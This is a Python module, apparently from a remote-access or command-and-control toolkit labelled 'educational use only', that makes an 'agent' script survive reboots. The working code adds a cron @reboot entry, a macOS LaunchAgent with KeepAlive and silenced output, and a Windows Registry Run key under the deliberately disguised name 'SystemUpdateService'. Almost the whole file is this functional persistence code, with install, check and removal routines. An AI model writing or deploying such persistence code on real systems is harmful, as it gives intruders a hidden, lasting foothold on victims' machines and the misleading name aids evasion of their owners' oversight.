"""
Persistence mechanisms for agent
Ensures agent survives reboots

⚠️ EDUCATIONAL USE ONLY - Authorized environments only
"""
import os
import platform
import subprocess
from pathlib import Path
import sys
_project_root = str(Path(__file__).parent.parent)
if _project_root not in sys.path:
    sys.path.insert(0, _project_root)


class PersistenceManager:
    """Manages agent persistence across reboots"""

    def __init__(self, agent_path: str = None):
        """
        Initialize persistence manager
        agent_path: Full path to agent executable
        """
        if agent_path is None:
            # Use current agent.py path
            agent_path = str(Path(__file__).parent / "agent.py")

        self.agent_path = os.path.abspath(agent_path)
        self.system = platform.system()

    def install(self) -> tuple[bool, str]:
        """
        Install persistence mechanism based on OS
        Returns: (success, message)
        """
        if self.system == 'Linux' or self.system == 'Darwin':
            return self._install_unix()
        elif self.system == 'Windows':
            return self._install_windows()
        else:
            return False, f"Unsupported OS: {self.system}"

    def remove(self) -> tuple[bool, str]:
        """
        Remove persistence mechanism
        Returns: (success, message)
        """
        if self.system == 'Linux' or self.system == 'Darwin':
            return self._remove_unix()
        elif self.system == 'Windows':
            return self._remove_windows()
        else:
            return False, f"Unsupported OS: {self.system}"

    def _install_unix(self) -> tuple[bool, str]:
        """Install persistence on Unix-like systems (cron)"""
        try:
            # Get Python interpreter path
            python_path = sys.executable

            # Cron command
            cron_cmd = f"@reboot {python_path} {self.agent_path}"

            # Get current crontab
            try:
                current_cron = subprocess.check_output(['crontab', '-l'], stderr=subprocess.DEVNULL).decode()
            except subprocess.CalledProcessError:
                current_cron = ""

            # Check if already installed
            if cron_cmd in current_cron:
                return True, "Persistence already installed (cron)"

            # Add to crontab
            new_cron = current_cron + f"\n{cron_cmd}\n"

            # Write new crontab
            process = subprocess.Popen(['crontab', '-'], stdin=subprocess.PIPE)
            process.communicate(input=new_cron.encode())

            if process.returncode == 0:
                return True, "Persistence installed (cron @reboot)"
            else:
                return False, "Failed to update crontab"

        except Exception as e:
            return False, f"Cron installation failed: {e}"

    def _remove_unix(self) -> tuple[bool, str]:
        """Remove persistence from Unix-like systems"""
        try:
            # Get current crontab
            current_cron = subprocess.check_output(['crontab', '-l'], stderr=subprocess.DEVNULL).decode()

            # Remove agent lines
            lines = current_cron.split('\n')
            new_lines = [line for line in lines if self.agent_path not in line]
            new_cron = '\n'.join(new_lines)

            # Write new crontab
            process = subprocess.Popen(['crontab', '-'], stdin=subprocess.PIPE)
            process.communicate(input=new_cron.encode())

            if process.returncode == 0:
                return True, "Persistence removed from cron"
            else:
                return False, "Failed to update crontab"

        except Exception as e:
            return False, f"Cron removal failed: {e}"

    def _install_windows(self) -> tuple[bool, str]:
        """Install persistence on Windows (Registry Run key)"""
        try:
            import winreg

            # Get Python interpreter path
            python_path = sys.executable

            # Registry path
            key_path = r"Software\Microsoft\Windows\CurrentVersion\Run"

            # Value name (use something innocuous)
            value_name = "SystemUpdateService"

            # Command to run
            command = f'"{python_path}" "{self.agent_path}"'

            # Open registry key
            key = winreg.OpenKey(winreg.HKEY_CURRENT_USER, key_path, 0, winreg.KEY_WRITE)

            # Set value
            winreg.SetValueEx(key, value_name, 0, winreg.REG_SZ, command)

            # Close key
            winreg.CloseKey(key)

            return True, f"Persistence installed (Registry Run key: {value_name})"

        except ImportError:
            return False, "winreg module not available (not Windows?)"
        except Exception as e:
            return False, f"Registry installation failed: {e}"

    def _remove_windows(self) -> tuple[bool, str]:
        """Remove persistence from Windows"""
        try:
            import winreg

            key_path = r"Software\Microsoft\Windows\CurrentVersion\Run"
            value_name = "SystemUpdateService"

            # Open registry key
            key = winreg.OpenKey(winreg.HKEY_CURRENT_USER, key_path, 0, winreg.KEY_WRITE)

            # Delete value
            try:
                winreg.DeleteValue(key, value_name)
                winreg.CloseKey(key)
                return True, "Persistence removed from Registry"
            except FileNotFoundError:
                winreg.CloseKey(key)
                return True, "Persistence was not installed"

        except ImportError:
            return False, "winreg module not available (not Windows?)"
        except Exception as e:
            return False, f"Registry removal failed: {e}"

    def check_installed(self) -> bool:
        """Check if persistence is currently installed"""
        if self.system == 'Linux' or self.system == 'Darwin':
            try:
                crontab = subprocess.check_output(['crontab', '-l'], stderr=subprocess.DEVNULL).decode()
                return self.agent_path in crontab
            except:
                return False

        elif self.system == 'Windows':
            try:
                import winreg
                key_path = r"Software\Microsoft\Windows\CurrentVersion\Run"
                key = winreg.OpenKey(winreg.HKEY_CURRENT_USER, key_path, 0, winreg.KEY_READ)
                value_name = "SystemUpdateService"
                try:
                    value, _ = winreg.QueryValueEx(key, value_name)
                    winreg.CloseKey(key)
                    return self.agent_path in value
                except FileNotFoundError:
                    winreg.CloseKey(key)
                    return False
            except:
                return False

        return False


class LaunchAgentPersistence:
    """
    macOS LaunchAgent persistence (more reliable than cron)
    Creates a LaunchAgent plist file
    """

    def __init__(self, agent_path: str = None):
        if agent_path is None:
            agent_path = str(Path(__file__).parent / "agent.py")

        self.agent_path = os.path.abspath(agent_path)
        self.plist_name = "com.user.aptsheet"
        self.plist_path = Path.home() / "Library/LaunchAgents" / f"{self.plist_name}.plist"

    def install(self) -> tuple[bool, str]:
        """Install LaunchAgent"""
        if platform.system() != 'Darwin':
            return False, "LaunchAgent is macOS-only"

        try:
            # Create LaunchAgents directory if it doesn't exist
            self.plist_path.parent.mkdir(parents=True, exist_ok=True)

            # Get Python path
            python_path = sys.executable

            # Create plist content
            plist_content = f'''<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <key>Label</key>
    <string>{self.plist_name}</string>
    <key>ProgramArguments</key>
    <array>
        <string>{python_path}</string>
        <string>{self.agent_path}</string>
    </array>
    <key>RunAtLoad</key>
    <true/>
    <key>KeepAlive</key>
    <true/>
    <key>StandardOutPath</key>
    <string>/dev/null</string>
    <key>StandardErrorPath</key>
    <string>/dev/null</string>
</dict>
</plist>'''

            # Write plist file
            with open(self.plist_path, 'w') as f:
                f.write(plist_content)

            # Load LaunchAgent
            subprocess.run(['launchctl', 'load', str(self.plist_path)], check=True)

            return True, f"LaunchAgent installed: {self.plist_path}"

        except Exception as e:
            return False, f"LaunchAgent installation failed: {e}"

    def remove(self) -> tuple[bool, str]:
        """Remove LaunchAgent"""
        if platform.system() != 'Darwin':
            return False, "LaunchAgent is macOS-only"

        try:
            # Unload LaunchAgent
            subprocess.run(['launchctl', 'unload', str(self.plist_path)], stderr=subprocess.DEVNULL)

            # Remove plist file
            if self.plist_path.exists():
                self.plist_path.unlink()

            return True, "LaunchAgent removed"

        except Exception as e:
            return False, f"LaunchAgent removal failed: {e}"


# Example usage
if __name__ == '__main__':
    print("=== Persistence Manager Demo ===")
    print("⚠️  EDUCATIONAL USE ONLY - Authorized environments only\n")

    pm = PersistenceManager()

    print(f"System: {pm.system}")
    print(f"Agent path: {pm.agent_path}")
    print(f"Currently installed: {pm.check_installed()}\n")

    # Show what would be installed (don't actually install)
    print("[*] This demo shows persistence mechanisms but doesn't install them")
    print("[*] Use at your own risk in authorized environments only\n")

    if pm.system == 'Linux' or pm.system == 'Darwin':
        print("Unix persistence method: cron @reboot")
        print(f"  Command: @reboot {sys.executable} {pm.agent_path}")

    elif pm.system == 'Windows':
        print("Windows persistence method: Registry Run key")
        print(f"  Key: HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run")
        print(f"  Value: SystemUpdateService")

    print("\nTo actually install:")
    print("  success, msg = pm.install()")
    print("\nTo remove:")
    print("  success, msg = pm.remove()")
